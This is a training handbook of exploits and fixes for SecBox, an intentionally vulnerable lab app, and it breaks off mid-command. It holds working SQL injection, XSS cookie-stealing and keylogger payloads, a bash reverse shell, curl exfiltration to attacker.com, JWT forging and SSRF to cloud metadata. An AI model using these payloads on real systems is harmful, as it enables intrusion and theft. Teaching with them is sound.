# SecBox Attack Guide & Remediation Handbook

**Comprehensive penetration testing guide** for all 16 intentionally planted vulnerabilities in SecBox.

> **⚠️ WARNING:** This document describes actual exploitation techniques for authorized security testing only.
> Use only against SecBox instances you own or have explicit permission to test.

---

## Table of Contents

1. [Getting Started — Pre-attack Setup](#1-getting-started)
2. [🔴 Critical Severity](#2-critical-severity-5-vulnerabilities)
   - [2.1 Leaked AWS Secret](#21-leaked-aws-secret-cwe-798)
   - [2.2 SQL Injection](#22-sql-injection-cwe-89)
   - [2.3 Stored XSS](#23-stored-xss-cwe-79)
   - [2.4 Leaked GCP Service Account Key](#24-leaked-gcp-service-account-key-cwe-200)
   - [2.5 Command Injection](#25-command-injection-cwe-78)
3. [🟠 High Severity](#3-high-severity-4-vulnerabilities)
   - [3.1 Reflected XSS](#31-reflected-xss-cwe-79)
   - [3.2 IDOR — Insecure Direct Object Reference](#32-idor-cwe-639)
   - [3.3 SSRF — Server-Side Request Forgery](#33-ssrf-cwe-918)
   - [3.4 Broken Authentication](#34-broken-authentication-cwe-287)
4. [🟡 Medium Severity](#4-medium-severity-5-vulnerabilities)
   - [4.1 Insecure Deserialization](#41-insecure-deserialization-cwe-502)
   - [4.2 Mass Assignment](#42-mass-assignment-cwe-915)
   - [4.3 Hardcoded Encryption Key](#43-hardcoded-encryption-key-cwe-321)
   - [4.4 Directory Traversal](#44-directory-traversal-cwe-22)
   - [4.5 Security Misconfiguration](#45-security-misconfiguration-cwe-200)
5. [🧱 Infrastructure Vulnerabilities](#5-infrastructure-vulnerabilities)
   - [5.1 K8s Security Misconfiguration](#51-k8s-security-misconfiguration)
   - [5.2 Docker Misconfiguration](#52-docker-misconfiguration)
6. [Remediation Summary Table](#6-remediation-summary-table)
7. [Detection with AccuKnox](#7-detection-with-accuknox)

---

## 1. Getting Started

### Pre-attack Setup

Before you begin, ensure the SecBox backend is running:

```bash
# Start via Docker
docker compose up --build

# Or verify it's already running
curl http://localhost:3000/api/health
```

Expected response:
```json
{
  "status": "ok",
  "version": "v20.x.x",
  "platform": "linux",
  "hostname": "...",
  "database": "connected (4 users)",
  "memory": { ... },
  "env": {
    "NODE_ENV": "production",
    "JWT_SECRET": "secbox-jwt-secret-key-2024",
    "AWS_ACCESS_KEY_ID": "AKIAIOSFODNN7EXAMPLE"
  }
}
```

### Tools You'll Need

| Tool | Purpose |
|---|---|
| `curl` | API interaction, exploitation |
| `jq` | Parse JSON responses |
| `sqlmap` | Automated SQL Injection |
| Browser DevTools | XSS testing |
| `kubectl` | K8s config inspection |
| `dive` | Docker layer analysis |
| `python3` | SSRF proxy scripts |

### Authentication

Some endpoints require JWT authentication. To get a token:

```bash
# Get admin token
curl -s -X POST http://localhost:3000/api/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"password123"}' | jq -r '.token'
```

Save it for later use:
```bash
export TOKEN="<the-token-from-above>"
```

---

## 2. 🔴 Critical Severity (5 Vulnerabilities)

---

### 2.1 Leaked AWS Secret — CWE-798

**Severity:** 🔴 Critical
**Detection:** AccuKnox ASPM (Secret Scanning)
**Difficulty:** ⭐ Easy
**Location:** `backend/src/config/credentials.js`

#### What

Hardcoded AWS Access Key ID and Secret Access Key are embedded directly in source code. These keys appear to belong to a production IAM user with broad S3 permissions.

#### Why This Happens

Developers often hardcode credentials during development for convenience and forget to remove them before committing. The `credentials.js` file contains cloud provider secrets that should be stored in a secrets manager (AWS Secrets Manager, HashiCorp Vault) or injected via environment variables at deployment time.

#### How to Exploit

**Step 1:** Access the credentials file directly via the config endpoint:

```bash
curl -s http://localhost:3000/api/config/credentials | jq '.aws'
```

Response:
```json
{
  "accessKeyId": "AKIAIOSFODNN7EXAMPLE",
  "secretAccessKey": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
  "region": "us-east-1",
  "s3Bucket": "secbox-production-data"
}
```

**Step 2:** Or read the config backup endpoint which dumps everything:

```bash
curl -s http://localhost:3000/api/config/backup | jq '.credentials'
```

**Step 3:** Or simply read the source file directly (if you have filesystem access):

```bash
cat backend/src/config/credentials.js
```

**Step 4:** Use the leaked AWS keys to access resources (in a real scenario):

```bash
# Configure AWS CLI with leaked credentials
aws configure set aws_access_key_id AKIAIOSFODNN7EXAMPLE
aws configure set aws_secret_access_key wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY

# List S3 buckets (if keys are valid)
aws s3 ls s3://secbox-production-data/

# Get caller identity
aws sts get-caller-identity
```

#### Impact

| Aspect | Detail |
|---|---|
| **Confidentiality** | Unauthorized access to all S3 data, RDS snapshots, EC2 instances |
| **Integrity** | Ability to modify/delete cloud resources, tamper with data |
| **Availability** | Can terminate instances, delete buckets, cripple infrastructure |
| **Lateral Movement** | IAM roles can be used to pivot to other AWS services |
| **Financial** | Resource creation leads to unexpected AWS bills |

Notes on the fake key: `AKIAIOSFODNN7EXAMPLE` is the well-known example key from AWS documentation. In a real environment, a non-example key would grant actual access.

#### Remediation

| # | Fix | Implementation |
|---|---|---|
| 1 | **Remove hardcoded keys** | Delete credential literals from source code |
| 2 | **Use environment variables** | `process.env.AWS_ACCESS_KEY_ID` injected at runtime |
| 3 | **Secrets management** | AWS Secrets Manager, HashiCorp Vault, or Kubernetes Secrets |
| 4 | **IAM roles (best)** | For EC2/EKS, attach IAM roles — no keys needed |
| 5 | **Secret scanning** | Enable pre-commit hooks (e.g., `truffleHog`, `git-secrets`) |
| 6 | **Rotate exposed keys** | Immediately invalidate compromised credentials |
| 7 | **Least privilege** | Ensure IAM policies grant minimum required permissions |

**Secure code example:**

```javascript
// ❌ VULNERABLE: Hardcoded
const aws = {
  accessKeyId: 'AKIAIOSFODNN7EXAMPLE',
  secretAccessKey: 'wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY'
};

// ✅ SECURE: Environment variables
const aws = {
  accessKeyId: process.env.AWS_ACCESS_KEY_ID,
  secretAccessKey: process.env.AWS_SECRET_ACCESS_KEY
};

// ✅ BEST: IAM Role (EC2/EKS) — no keys in application at all
const { fromInstanceMetadata } = require('@aws-sdk/credential-providers');
```

---

### 2.2 SQL Injection — CWE-89

**Severity:** 🔴 Critical
**Detection:** AccuKnox ASPM (SAST)
**Difficulty:** ⭐⭐ Medium
**Location:** `backend/src/routes/auth.js` (POST `/api/login`)
**Also in:** `routes/users.js`, `routes/search.js`, `routes/orders.js`

#### What

User-supplied `username` and `password` fields are concatenated directly into a SQL query string without parameterization or escaping.

#### Why This Happens

The application builds SQL queries using JavaScript template literals (string interpolation) instead of using prepared statements with parameterized queries. This allows an attacker to inject SQL syntax by providing specially crafted input.

❌ Vulnerable code in `auth.js`:
```javascript
const query = `SELECT * FROM users WHERE username = '${username}' 
               AND password_hash = '${crypto.createHash('md5').update(password).digest('hex')}'`;
const user = db.prepare(query).get();
```

#### How to Exploit

**Technique 1: Authentication Bypass**

```bash
# SQLi: Bypass login entirely
curl -s -X POST http://localhost:3000/api/login \
  -H 'Content-Type: application/json' \
  -d "{\"username\":\"' OR '1'='1' --\",\"password\":\"anything\"}" | jq
```

What happens: The query becomes:
```sql
SELECT * FROM users WHERE username = '' OR '1'='1' --' AND password_hash = '...'
```

The `--` comments out the password check, `OR '1'='1'` matches all rows. The first user (admin) is returned.

Response:
```json
{
  "token": "eyJhbGciOiJIUzI1NiIs...",
  "user": {
    "id": 1,
    "username": "admin",
    "role": "admin",
    "credit_card": "4111-1111-1111-1111",
    "api_key": "sk-live-3f8a2b1c9d7e4f5a6b3c2d1e0f9a8b7c"
  }
}
```

**Technique 2: Specific User Login**

```bash
# Login as a specific user without knowing their password
curl -s -X POST http://localhost:3000/api/login \
  -H 'Content-Type: application/json' \
  -d "{\"username\":\"alice' --\",\"password\":\"anything\"}" | jq '.user.username'
```

**Technique 3: UNION-based Data Extraction**

```bash
# Extract database schema information
curl -s "http://localhost:3000/api/search?q=' UNION SELECT 1, 'sqlite_version()', sqlite_version(), 4, 5 --" | jq
```

```bash
# Extract all user credentials
curl -s "http://localhost:3000/api/search?q=' UNION SELECT id, username, password_hash, email, role FROM users --" | jq '.results.products'
```

**Technique 4: Blind SQL Injection (via search timing)**

```bash
# Time-based detection
curl -s "http://localhost:3000/api/search?q=test' OR (SELECT CASE WHEN (1=1) THEN randomblob(10000000) ELSE 1 END) --"
```

#### Impact

| Aspect | Detail |
|---|---|
| **Authentication bypass** | Login as any user without credentials |
| **Data extraction** | Full database contents: users, credit cards, orders, passwords |
| **Privilege escalation** | Extract admin hashes, forge sessions |
| **Data modification** | Some endpoints allow INSERT/UPDATE via injection |

#### Remediation

| # | Fix | Implementation |
|---|---|---|
| 1 | **Parameterized queries (P0)** | Use `?` placeholders instead of interpolation |
| 2 | **Input validation** | Validate username format (alphanumeric, length limits) |
| 3 | **Least privilege DB user** | App DB user should only have required permissions |
| 4 | **WAF/IDS** | Deploy Web Application Firewall with SQLi rules |
| 5 | **ORM framework** | Use Sequelize, Prisma, or TypeORM |

**Secure code example:**

```javascript
// ❌ VULNERABLE: String interpolation
const query = `SELECT * FROM users WHERE username = '${username}'`;
const user = db.prepare(query).get();

// ✅ SECURE: Parameterized query
const user = db.prepare('SELECT * FROM users WHERE username = ? AND password_hash = ?').get(username, passwordHash);

// ✅ BEST: Use an ORM
// const user = await User.findOne({ where: { username, passwordHash } });
```

---

### 2.3 Stored XSS — CWE-79

**Severity:** 🔴 Critical
**Detection:** AccuKnox ASPM (SAST/DAST)
**Difficulty:** ⭐ Easy
**Location:** `backend/src/routes/comments.js` (GET/POST `/api/comments`)

#### What

User-supplied comment text is stored in the database and served to all users without any sanitization or encoding. Any HTML or JavaScript embedded in a comment will execute when the comments page is viewed by another user.

#### Why This Happens

The application returns the `text` field directly as stored without passing through any output encoding function. A `<script>` tag in a comment is preserved verbatim in the database and returned as-is in the API response.

#### How to Exploit

**Step 1:** Post a comment with a JavaScript payload:

```bash
# Store XSS payload in a comment
curl -s -X POST http://localhost:3000/api/comments \
  -H 'Content-Type: application/json' \
  -d '{"username":"attacker","text":"<script>alert(document.cookie)</script>"}' | jq
```

Response:
```json
{
  "id": 4,
  "username": "attacker",
  "text": "<script>alert(document.cookie)</script>",
  "created_at": "2026-07-29T12:00:00.000Z"
}
```

**Step 2:** Any user viewing comments will receive the unsanitized payload:

```bash
# The XSS payload is preserved in the response
curl -s http://localhost:3000/api/comments | jq '.comments[3].text'
# "<script>alert(document.cookie)</script>"
```

**Step 3:** More dangerous payloads (for educational purposes only):

```html
<!-- Steal cookies (if HttpOnly flag is missing) -->
<script>fetch('https://attacker.com/steal?c='+document.cookie)</script>

<!-- Defacement -->
<img src=x onerror="document.body.innerHTML='<h1>HACKED</h1>'">

<!-- Keylogger (for demo authentication pages) -->
<script>
document.addEventListener('keydown', e => {
  fetch('https://attacker.com/k?k='+e.key);
});
</script>

<!-- Phishing form overlay -->
<script>
const form = '<div style="position:fixed;top:0;left:0;width:100%;height:100%;background:rgba(0,0,0,0.5);z-index:9999"><div style="background:white;padding:40px;margin:20% auto;max-width:400px;border-radius:10px"><h2>Session Expired</h2><p>Please re-enter your password:</p><input id=pwd type=password placeholder="Password"><button onclick="fetch(\'/api/steal?p=\'+document.getElementById(\'pwd\').value)">Submit</button></div></div>';
document.body.innerHTML = form + document.body.innerHTML;
</script>
```

#### Impact

| Aspect | Detail |
|---|---|
| **Session hijacking** | Steal cookies, impersonate users |
| **Data theft** | Exfiltrate page content, form data, local storage |
| **Defacement** | Modify page appearance for all users |
| **Phishing** | Render fake login forms over legitimate content |
| **Drive-by download** | Redirect users to malware-hosting sites |
| **Worm propagation** | Auto-post XSS payload comments to infect more users |

#### Remediation

| # | Fix | Implementation |
|---|---|---|
| 1 | **Output encoding** | Encode HTML entities: `<` → `&lt;`, `>` → `&gt;` |
| 2 | **Content Security Policy** | `Content-Security-Policy: default-src 'self'` |
| 3 | **Input sanitization** | Strip HTML tags from input (DOMPurify, sanitize-html) |
| 4 | **HttpOnly cookies** | `Set-Cookie: ...; HttpOnly` prevents JS cookie access |
| 5 | **X-XSS-Protection header** | `X-XSS-Protection: 1; mode=block` |

**Secure code example:**

```javascript
// ❌ VULNERABLE: Returns raw, unsanitized content
res.json({ text: comment.text });

// ✅ SECURE: Output encode before returning
const he = require('he');
res.json({ text: he.encode(comment.text) });

// ✅ BEST: Strip dangerous tags on input + output encode
const createDOMPurify = require('dompurify');
const { JSDOM } = require('jsdom');
const window = new JSDOM('').window;
const DOMPurify = createDOMPurify(window);

const clean = DOMPurify.sanitize(req.body.text);  // Strips <script> etc.
db.run('INSERT INTO comments (username, text) VALUES (?, ?)', [username, clean]);
```

---

### 2.4 Leaked GCP Service Account Key — CWE-200

**Severity:** 🔴 Critical
**Detection:** AccuKnox ASPM (Secret Scanning) / KSPM (Cloud Credentials)
**Difficulty:** ⭐ Easy
**Location:** `backend/src/secrets/gcp-service-account.json` (exposed via `/api/config/backup`)

#### What

A full Google Cloud Platform service account JSON key file is stored in the application files and exposed through an unauthenticated API endpoint. The key includes a private key, client email, and full cloud-platform scopes.

#### Why This Happens

The GCP service account key is stored as a static JSON file in the application source under `src/secrets/`. The `/api/config/backup` endpoint reads from the filesystem and returns the file content with no authentication checks.

#### How to Exploit

**Step 1:** Access the config backup endpoint (no auth required):

```bash
curl -s http://localhost:3000/api/config/backup | jq '.gcp'
```

Response:
```json
{
  "type": "service_account",
  "project_id": "secbox-production-439012",
  "private_key_id": "a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8a9b0",
  "private_key": "-----BEGIN PRIVATE KEY-----\nMIIEvgIBADANBgkqhkiG9w0BAQEFAASCBKgwggSkAgEAAoIBAQDC+FuGx7f2LtYI\n...",
  "client_email": "secbox-scanner@secbox-production-439012.iam.gserviceaccount.com",
  "client_id": "123456789012345678901",
  "scopes": [
    "https://www.googleapis.com/auth/cloud-platform",
    "https://www.googleapis.com/auth/compute",
    "https://www.googleapis.com/auth/storage.full"
  ]
}
```

**Step 2:** In a real scenario, use `gcloud` to authenticate with the leaked key:

```bash
# Save the key to a file
curl -s http://localhost:3000/api/config/backup | jq '.gcp' > leaked-sa-key.json

# Authenticate with gcloud
gcloud auth activate-service-account --key-file=leaked-sa-key.json

# Now you have full GCP access
gcloud projects list
gcloud compute instances list
gsutil ls gs://secbox-production-data/
```

**Step 3:** Or use the key programmatically:

```python
from google.cloud import storage

# Authenticate with leaked key
client = storage.Client.from_service_account_json('leaked-sa-key.json')

# List all buckets
buckets = list(client.list_buckets())
print(f"Accessed {len(buckets)} buckets")

# Download sensitive data
bucket = client.get_bucket('secbox-production-data')
blob = bucket.blob('backups/database-latest.sql')
print(blob.download_as_string())
```

**Step 4:** The same backup endpoint also reveals other secrets:

```bash
# Database credentials
curl -s http://localhost:3000/api/config/backup | jq '.database'

# Internal API secrets
curl -s http://localhost:3000/api/config/backup | jq '.internal_secrets'

# The full credentials.js file content
curl -s http://localhost:3000/api/config/backup | jq '.credentials.raw'
```

#### Impact

| Aspect | Detail |
|---|---|
| **Cloud takeover** | Full GCP project access with broad scopes |
| **Data breach** | Access all GCS buckets, BigQuery datasets, Cloud SQL |
| **Compute access** | Create/modify/delete VM instances (compute scope) |
| **Lateral movement** | Use GCP metadata to pivot to other services |
| **Financial** | Crypto-mining on stolen compute resources |
| **Persistence** | Create new service accounts, backdoor the project |

#### Remediation

| # | Fix | Implementation |
|---|---|---|
| 1 | **Delete file from source** | Remove `gcp-service-account.json` from repository |
| 2 | **Use Workload Identity** | For GKE: bind K8s SA to GCP IAM — no key file needed |
| 3 | **Rotate exposed key** | In GCP Console: IAM → Service Accounts → Delete key |
| 4 | **Restrict scopes** | Remove `cloud-platform` scope, grant only required permissions |
| 5 | **Authenticate access** | Add auth middleware to `/api/config/*` endpoints |
| 6 | **Audit API access** | Remove endpoints that dump entire application state |
| 7 | **GitGuardian / Secret scanning** | Prevent key commits with pre-commit hooks |

**Secure architecture:**

```
❌ VULNERABLE: Service account key file in source
src/secrets/gcp-service-account.json

✅ SECURE: Workload Identity (GKE)
Kubernetes SA → GCP IAM binding (no key file)

✅ SECURE: Short-lived tokens
// Use metadata server (always available on GCE/GKE)
const { GoogleAuth } = require('google-auth-library');
const auth = new GoogleAuth();
const client = await auth.getClient();
```

---

### 2.5 Command Injection — CWE-78

**Severity:** 🔴 Critical
**Detection:** AccuKnox ASPM (SAST) / CWPP (Runtime)
**Difficulty:** ⭐⭐ Medium
**Location:** `backend/src/routes/admin.js` (POST `/api/admin/ping`)

#### What

The ping administration tool passes a user-supplied `hostname` parameter directly to Node.js's `exec()` function without sanitization. This allows arbitrary command execution on the server.

#### Why This Happens

The application uses `child_process.exec()` which runs commands through a shell (`/bin/sh -c`). When user input is concatenated into the command string without escaping, shell metacharacters (`;`, `|`,  `` ` ``, `$()`) enable the execution of additional commands.

❌ Vulnerable code:
```javascript
const command = `ping -c 4 ${hostname}`;
exec(command, { timeout: 5000 }, (error, stdout, stderr) => { ... });
```

#### How to Exploit

**Prerequisite:** This endpoint requires admin-level authentication. First, get an admin token:

```bash
# Login as admin via SQLi (or with password: password123)
TOKEN=$(curl -s -X POST http://localhost:3000/api/login \
  -H 'Content-Type: application/json' \
  -d "{\"username\":\"' OR '1'='1' --\",\"password\":\"x\"}" | jq -r '.token')
```

**Step 1:** Basic command injection:

```bash
# List files in current directory
curl -s -X POST http://localhost:3000/api/admin/ping \
  -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"hostname":"localhost; ls -la"}' | jq '.output'
```

**Step 2:** Read sensitive files:

```bash
# Read the credentials file
curl -s -X POST http://localhost:3000/api/admin/ping \
  -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"hostname":"localhost; cat /app/src/config/credentials.js"}' | jq '.output'
```

**Step 3:** Reverse shell (in a real pentest):

```bash
# Execute a reverse shell (replace with your listener IP)
curl -s -X POST http://localhost:3000/api/admin/ping \
  -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"hostname":"localhost; bash -i >& /dev/tcp/10.0.0.5/4444 0>&1"}'
```

**Step 4:** Data exfiltration:

```bash
# Send database to an attacker-controlled server
curl -s -X POST http://localhost:3000/api/admin/ping \
  -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"hostname":"localhost; curl -X POST -d @/app/data/secbox.db https://attacker.com/exfil"}'
```

**Step 5:** Use the eval endpoint (RCE):

```bash
# The /api/admin/eval endpoint is even more direct RCE
curl -s -X POST http://localhost:3000/api/admin/eval \
  -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"code":"require(\"fs\").readdirSync(\"/etc\")"}' | jq '.result'
```

#### Impact

| Aspect | Detail |
|---|---|
| **Full server compromise** | Execute arbitrary commands as the container user (root) |
| **Data theft** | Read database, config files, environment variables |
| **Persistence** | Install backdoors, cron jobs, SSH keys |
| **Container escape** | From privileged container, can access host system |
| **Lateral movement** | Use compromised host to attack internal network |
| **Ransomware** | Encrypt application data |

#### Remediation

| # | Fix | Implementation |
|---|---|---|
| 1 | **Avoid shell execution** | Use `execFile()` or `spawn()` instead of `exec()` |
| 2 | **Input validation** | Hostname should match `^[a-zA-Z0-9.-]+$` only |
| 3 | **Use ping library** | `node-ping` npm package instead of shell command |
| 4 | **Least privilege** | Container should not run as root |
| 5 | **Remove eval endpoint** | Delete `/api/admin/eval` entirely |
| 6 | **Sandboxing** | Run admin tools in isolated containers with no network |
| 7 | **Runtime protection** | AppArmor, seccomp profiles to restrict syscalls |

**Secure code example:**

```javascript
// ❌ VULNERABLE: Shell execution with user input
const command = `ping -c 4 ${hostname}`;
exec(command, callback);

// ✅ SECURE: No shell, no injection possible
const ping = require('ping');
ping.promise.probe(hostname, { min_reply: 4 }).then(result => {
  res.json({ output: result.output });
});

// ✅ MORE SECURE: Validate input format
if (!/^[a-zA-Z0-9._-]+$/.test(hostname)) {
  return res.status(400).json({ error: 'Invalid hostname format' });
}
```

---

## 3. 🟠 High Severity (4 Vulnerabilities)

---

### 3.1 Reflected XSS — CWE-79

**Severity:** 🟠 High
**Detection:** AccuKnox ASPM (DAST)
**Difficulty:** ⭐ Easy
**Location:** `backend/src/routes/search.js` (GET `/api/search?q=`)

#### What

The search query parameter `q` is echoed back in the API response without HTML encoding. When a user clicks a crafted link, the JavaScript executes in their browser context.

#### How to Exploit

```bash
# The XSS payload is reflected in the response
curl -s "http://localhost:3000/api/search?q=<script>alert('XSS')</script>" | jq '.query'
# "<script>alert('XSS')</script>"

# Also reflected in error responses
curl -s "http://localhost:3000/api/search?q=<img%20src=x%20onerror=alert(1)>" | jq '.query'
```

**Crafted attack URL (send to victim):**
```
http://localhost:3000/api/search?q=<script>new Image().src='https://attacker.com/steal?c='+document.cookie</script>
```

---

### 3.2 IDOR — CWE-639

**Severity:** 🟠 High
**Detection:** AccuKnox ASPM (DAST)
**Difficulty:** ⭐⭐ Medium
**Location:** `backend/src/routes/orders.js` (GET `/api/orders/:id`)  
**Also in:** `backend/src/routes/users.js` (GET `/api/users/:id`)

#### What

Order and user detail endpoints never verify that the requesting user owns the resource. By simply changing the numeric ID in the URL, any authenticated user can access any other user's orders and personal data.

#### How to Exploit

**Step 1:** Login as a regular user:

```bash
TOKEN=$(curl -s -X POST http://localhost:3000/api/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"alice","password":"password123"}' | jq -r '.token')
```

**Step 2:** Access another user's order:

```bash
# Alice (user_id=2) should only see her own orders
# But she can access admin's orders (user_id=1)
curl -s http://localhost:3000/api/orders/1 \
  -H "Authorization: Bearer $TOKEN" | jq
```

Response:
```json
{
  "order": {
    "id": 1,
    "user_id": 1,
    "product": "Enterprise License v4",
    "amount": 49999.99,
    "status": "completed"
  },
  "owned_by": 1,
  "your_id": 2,
  "is_owner": false
}
```

The API even tells Alice she's NOT the owner — but it still returns the data!

**Step 3:** Enumerate all orders:

```bash
for i in {1..8}; do
  curl -s "http://localhost:3000/api/orders/$i" \
    -H "Authorization: Bearer $TOKEN" | jq '.order.product'
done
```

**Step 4:** Access other users' personal data:

```bash
# Access admin's profile with credit card
curl -s http://localhost:3000/api/users/1 \
  -H "Authorization: Bearer $TOKEN" | jq '{username, email, credit_card, api_key}'
```

Response:
```json
{
  "username": "admin",
  "email": "admin@secbox.demo",
  "credit_card": "4111-1111-1111-1111",
  "api_key": "sk-live-3f8a2b1c9d7e4f5a6b3c2d1e0f9a8b7c"
}
```

---

### 3.3 SSRF — CWE-918

**Severity:** 🟠 High
**Detection:** AccuKnox CWPP (Runtime)
**Difficulty:** ⭐⭐⭐ Hard
**Location:** `backend/src/routes/proxy.js` (POST `/api/proxy/fetch`)

#### What

The proxy endpoint fetches arbitrary URLs without any allowlist validation. It can be used to access internal cloud metadata endpoints, Kubernetes API, and other internal services.

#### How to Exploit

**Step 1:** Basic SSRF to access internal services:

```bash
TOKEN=$(curl -s -X POST http://localhost:3000/api/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"password123"}' | jq -r '.token')

# SSRF to localhost (access other endpoints as internal call)
curl -s -X POST http://localhost:3000/api/proxy/fetch \
  -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"target_url":"http://localhost:3000/api/config/credentials"}' | jq '.body | fromjson?.aws'
```

**Step 2:** Access cloud metadata endpoints (if running on cloud):

```bash
# AWS metadata (http://169.254.169.254/latest/meta-data/)
curl -s -X POST http://localhost:3000/api/proxy/fetch \
  -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"target_url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}' | jq '.body'

# GCP metadata
curl -s -X POST http://localhost:3000/api/proxy/fetch \
  -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"target_url":"http://metadata.google.internal/computeMetadata/v1/project/project-id"}' | jq '.body'
```

**Step 3:** Access Kubernetes internal services:

```bash
# Kubernetes API (if running in cluster)
curl -s -X POST http://localhost:3000/api/proxy/fetch \
  -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"target_url":"https://kubernetes.default.svc/api/v1/namespaces"}' | jq '.body'
```

---

### 3.4 Broken Authentication — CWE-287

**Severity:** 🟠 High
**Detection:** AccuKnox ASPM (SAST)
**Difficulty:** ⭐⭐ Medium
**Location:** `backend/src/middleware/auth.js`, `routes/auth.js`

#### What

The JWT signing secret is weak and hardcoded (`"secbox-jwt-secret-key-2024"`), tokens have an excessively long 7-day expiry, and there is no rate-limiting on login attempts, enabling brute-force attacks.

#### How to Exploit

**Technique 1: Forge admin tokens**

```bash
# Install PyJWT
pip install pyjwt

# Forge an admin token
python3 -c "
import jwt
token = jwt.encode({
    'id': 1,
    'username': 'admin', 
    'role': 'admin',
    'is_admin': 1,
    'iat': 0,
    'exp': 9999999999
}, 'secbox-jwt-secret-key-2024', algorithm='HS256')
print(token)
"
```

**Technique 2: Crack the JWT secret**

```bash
# Install hashcat JWT module or use john
# Save the token to a file
echo "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..." > token.jwt

# Use jwt_tool to crack
python3 jwt_tool.py token.jwt -C -d /usr/share/wordlists/rockyou.txt
```

**Technique 3: Brute force login (no rate limiting)**

```bash
# No rate limiting allows unlimited password attempts
for pass in $(cat passwords.txt); do
  response=$(curl -s -X POST http://localhost:3000/api/login \
    -H 'Content-Type: application/json' \
    -d "{\"username\":\"admin\",\"password\":\"$pass\"}")
  
  if echo "$response" | grep -q '"token"'; then
    echo "Password found: $pass"
    break
  fi
done
```

**Technique 4: User enumeration**

```bash
# The error messages reveal whether a username exists
curl -s -X POST http://localhost:3000/api/login \
  -d '{"username":"admin","password":"wrongpass"}' | jq
# {"error":"Invalid password","user_exists":true}

curl -s -X POST http://localhost:3000/api/login \
  -d '{"username":"nonexistent","password":"wrongpass"}' | jq
# {"error":"Invalid credentials"}
```

---

## 4. 🟡 Medium Severity (5 Vulnerabilities)

---

### 4.1 Insecure Deserialization — CWE-502

**Severity:** 🟠 High
**Detection:** AccuKnox ASPM (SAST)
**Difficulty:** ⭐⭐⭐ Hard
**Location:** `backend/src/routes/auth.js` (POST `/api/auth/deserialize`)

#### What

User-supplied session data is parsed via `JSON.parse()` and then used to make authorization decisions without validation. An attacker can craft session data that grants them admin privileges.

#### How to Exploit

```bash
# Forge a session that grants admin access
curl -s -X POST http://localhost:3000/api/auth/deserialize \
  -H 'Content-Type: application/json' \
  -d '{"session_data":"{\"role\":\"admin\",\"is_admin\":true}"}' | jq
```

Response:
```json
{
  "message": "Admin access granted",
  "session": {
    "role": "admin",
    "is_admin": true
  },
  "access_level": "full"
}
```

---

### 4.2 Mass Assignment — CWE-915

**Severity:** 🟡 Medium
**Detection:** AccuKnox ASPM (SAST)
**Difficulty:** ⭐⭐ Medium
**Location:** `backend/src/routes/users.js` (PUT `/api/users/profile`)

#### What

The profile update endpoint takes the entire request body and applies it directly to the user record in the database without filtering. A user can escalate their own privileges by setting `is_admin` or `role` fields.

#### How to Exploit

```bash
# Login as regular user
TOKEN=$(curl -s -X POST http://localhost:3000/api/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"alice","password":"password123"}' | jq -r '.token')

# Grant yourself admin privileges
curl -s -X PUT http://localhost:3000/api/users/profile \
  -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"is_admin":1,"role":"admin","credit_card":"0000-0000-0000-0000"}' | jq
```

Response:
```json
{
  "message": "Profile updated",
  "updated_fields": ["is_admin", "role", "credit_card"]
}
```

---

### 4.3 Hardcoded Encryption Key — CWE-321

**Severity:** 🟡 Medium
**Detection:** AccuKnox ASPM (Secret Scanning)
**Difficulty:** ⭐ Easy
**Location:** `backend/src/config/credentials.js`

#### What

A static AES-256-CBC encryption key is hardcoded in the configuration file. Any data encrypted with this key can be trivially decrypted by anyone who accesses the source code.

#### How to Exploit

```bash
# Get the encryption key
curl -s http://localhost:3000/api/config/credentials | jq '.encryption'
```

Response:
```json
{
  "key": "0123456789abcdef0123456789abcdef",
  "algorithm": "aes-256-cbc"
}
```

```python
# Decrypt any data encrypted with this key
from Crypto.Cipher import AES
import base64

key = bytes.fromhex('0123456789abcdef0123456789abcdef')
iv = bytes.fromhex('...')  # IV would be prepended to ciphertext
ciphertext = base64.b64decode('...')

cipher = AES.new(key, AES.MODE_CBC, iv)
plaintext = cipher.decrypt(ciphertext)
print(plaintext.rstrip(b'\x00').decode())
```

---

### 4.4 Directory Traversal — CWE-22

**Severity:** 🟡 Medium
**Detection:** AccuKnox ASPM (SAST)
**Difficulty:** ⭐⭐ Medium
**Location:** `backend/src/routes/admin.js` (POST `/api/admin/read-file`)

#### What

The file read endpoint does not sanitize the user-supplied `filename` parameter, allowing an attacker to read arbitrary files outside the application directory using `../` path traversal sequences.

#### How to Exploit

```bash
# Get admin token
TOKEN=$(curl -s -X POST http://localhost:3000/api/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"password123"}' | jq -r '.token')

# Read system files
curl -s -X POST http://localhost:3000/api/admin/read-file \
  -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"filename":"/etc/hostname"}' | jq '.content'

# Read the SQLite database
curl -s -X POST http://localhost:3000/api/admin/read-file \
  -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"filename":"/app/data/secbox.db"}' | jq '.content | length'
# Returns: 24576 (file size in bytes)

# Read environment files
curl -s -X POST http://localhost:3000/api/admin/read-file \
  -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $TOKEN" \
